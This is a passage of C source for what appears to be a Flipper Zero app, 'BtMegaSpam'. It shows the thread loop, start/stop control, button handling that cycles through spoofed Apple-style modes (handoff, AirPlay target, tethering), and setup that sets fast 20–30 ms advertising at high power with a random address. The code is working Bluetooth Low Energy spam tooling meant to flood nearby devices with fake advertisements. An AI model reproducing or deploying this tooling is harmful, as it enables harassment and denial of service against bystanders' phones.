            case ModeHandoff:        hold = 700;  break;
            case ModeAirplayTarget:  hold = 600;  break;
            case ModeTethering:      hold = 600;  break;
            default:                 hold = 400;  break;
            }
            hold_at = now + hold;
            if(beacon_on) {
                furi_mutex_acquire(app->mutex, FuriWaitForever);
                app->sent++;
                furi_mutex_release(app->mutex);
            }

        } else {
            /* Beacon running, same mode, same config, hold not expired.
             * Hardware is broadcasting. Just count it and wait.
             * No stop/start = no crash on high speed. */
            furi_mutex_acquire(app->mutex, FuriWaitForever);
            app->sent++;
            furi_mutex_release(app->mutex);
        }

        /* Sleep until next check. On fast speeds this is 5-20ms.
         * The hardware advertises on its own at adv_interval during this sleep.
         * We only wake up to check hold/mode/config. */
        uint32_t sleep_ms = hold_at - furi_get_tick();
        if(sleep_ms > gap) sleep_ms = gap;
        if(sleep_ms == 0) sleep_ms = 1;
        furi_thread_flags_wait(1, FuriFlagWaitAny, (uint32_t)sleep_ms);
    }

    if(beacon_on) furi_hal_bt_extra_beacon_stop();
    return 0;
}

/* ---------- control ---------- */

static void start_spam(SpamApp* app) {
    if(app->running) return;
    if(!app->radio_ok) {
        notification_message(app->notification, &sequence_single_vibro);
        return;
    }
    app->sent       = 0;
    app->start_tick = furi_get_tick();
    app->running    = true;
    app->thread     = furi_thread_alloc_ex("BtMegaSpam", 4096, spam_thread, app);
    furi_thread_start(app->thread);
    notification_message(app->notification, &sequence_display_backlight_enforce_on);
    notification_message(app->notification, &sequence_blink_start_cyan);
}

static void stop_spam(SpamApp* app) {
    if(!app->running) return;
    app->running = false;
    if(app->thread) {
        furi_thread_flags_set(furi_thread_get_id(app->thread), 1);
        furi_thread_join(app->thread);
        furi_thread_free(app->thread);
        app->thread = NULL;
    }
    if(furi_hal_bt_extra_beacon_is_active()) furi_hal_bt_extra_beacon_stop();
    notification_message(app->notification, &sequence_blink_stop);
    notification_message(app->notification, &sequence_display_backlight_enforce_auto);
}

static void restart_spam(SpamApp* app) {
    bool was_running = app->running;
    stop_spam(app);
    if(was_running) start_spam(app);
}

static void input_callback(InputEvent* event, void* ctx) {
    SpamApp* app = ctx;
    bool     changed      = true;
    bool     need_restart = false;

    furi_mutex_acquire(app->mutex, FuriWaitForever);

    switch(event->type) {
    case InputTypeShort:
        switch(event->key) {
        case InputKeyOk:
            if(app->running) {
                furi_mutex_release(app->mutex);
                stop_spam(app);
                view_port_update(app->view_port);
                return;
            }
            start_spam(app);
            break;
        case InputKeyLeft:
            app->mode = (app->mode + SPAM_MODE_COUNT - 1) % SPAM_MODE_COUNT;
            need_restart = true;
            break;
        case InputKeyRight:
            app->mode = (app->mode + 1) % SPAM_MODE_COUNT;
            need_restart = true;
            break;
        case InputKeyUp:
            app->intensity = (app->intensity + 1) % INTENSITY_COUNT;
            need_restart = true;
            break;
        case InputKeyDown:
            app->intensity = (app->intensity + INTENSITY_COUNT - 1) % INTENSITY_COUNT;
            need_restart = true;
            break;
        case InputKeyBack:
            app->exiting = true;
            furi_mutex_release(app->mutex);
            return;
        default:
            changed = false;
            break;
        }
        break;

    case InputTypeLong:
        if(event->key == InputKeyUp) {
            app->power = (app->power + 1) % POWER_COUNT;
            need_restart = true;
        } else if(event->key == InputKeyDown) {
            app->power = (app->power + POWER_COUNT - 1) % POWER_COUNT;
            need_restart = true;
        } else {
            changed = false;
        }
        break;

    case InputTypeRepeat:
        if(event->key == InputKeyLeft) {
            app->mode = (app->mode + SPAM_MODE_COUNT - 1) % SPAM_MODE_COUNT;
            need_restart = true;
        } else if(event->key == InputKeyRight) {
            app->mode = (app->mode + 1) % SPAM_MODE_COUNT;
            need_restart = true;
        } else {
            changed = false;
        }
        break;

    default:
        changed = false;
        break;
    }

    need_restart = need_restart && app->running;
    furi_mutex_release(app->mutex);

    if(need_restart) restart_spam(app);
    if(changed) view_port_update(app->view_port);
}

static void anim_timer_callback(void* ctx) {
    SpamApp* app = ctx;
    app->phase = (app->phase + 1) % 60;
    view_port_update(app->view_port);
}

/* ---------- entry ---------- */

int32_t bt_mega_spam_app(void* p) {
    UNUSED(p);

    GapExtraBeaconConfig prev_cfg;
    const GapExtraBeaconConfig* prev_ptr = furi_hal_bt_extra_beacon_get_config();
    if(prev_ptr) memcpy(&prev_cfg, prev_ptr, sizeof(prev_cfg));
    uint8_t prev_data[EXTRA_BEACON_MAX_DATA_SIZE];
    uint8_t prev_len = furi_hal_bt_extra_beacon_get_data(prev_data);
    bool    prev_active = furi_hal_bt_extra_beacon_is_active();
    if(prev_active) furi_hal_bt_extra_beacon_stop();

    SpamApp* app = malloc(sizeof(SpamApp));
    memset(app, 0, sizeof(SpamApp));
    app->mutex = furi_mutex_alloc(FuriMutexTypeNormal);

    app->radio_ok = furi_hal_bt_is_alive();

    app->base_config.adv_channel_map    = GapAdvChannelMapAll;
    app->base_config.adv_power_level   = GapAdvPowerLevel_6dBm;
    app->base_config.address_type      = GapAddressTypePublic;
    app->base_config.min_adv_interval_ms = 20;
    app->base_config.max_adv_interval_ms = 30;
    make_random_address(app->base_config.address);

    app->power     = 0;
    app->intensity = 3; /* TURBO = 20ms */
    app->mode      = 1;

    app->notification = furi_record_open(RECORD_NOTIFICATION);

    app->view_port = view_port_alloc();
    view_port_draw_callback_set(app->view_port, draw_callback, app);
    view_port_input_callback_set(app->view_port, input_callback, app);

    app->gui = furi_record_open(RECORD_GUI);
    gui_add_view_port(app->gui, app->view_port, GuiLayerFullscreen);

    app->anim_timer = furi_timer_alloc(anim_timer_callback, FuriTimerTypePeriodic, app);
    furi_timer_start(app->anim_timer, 100);

    while(!app->exiting) {
        furi_delay_ms(100);
    }

    furi_timer_stop(app->anim_timer);
    furi_timer_free(app->anim_timer);

    stop_spam(app);

    gui_remove_view_port(app->gui, app->view_port);
    view_port_free(app->view_port);
    furi_record_close(RECORD_GUI);
    furi_record_close(RECORD_NOTIFICATION);

    if(furi_hal_bt_extra_beacon_is_active()) furi_hal_bt_extra_beacon_stop();
    if(prev_ptr) furi_hal_bt_extra_beacon_set_config(&prev_cfg);
    furi_hal_bt_extra_beacon_set_data(prev_data, prev_len);
    if(prev_active) furi_hal_bt_extra_beacon_start();

    furi_mutex_free(app->mutex);
    free(app);
    return 0;
}
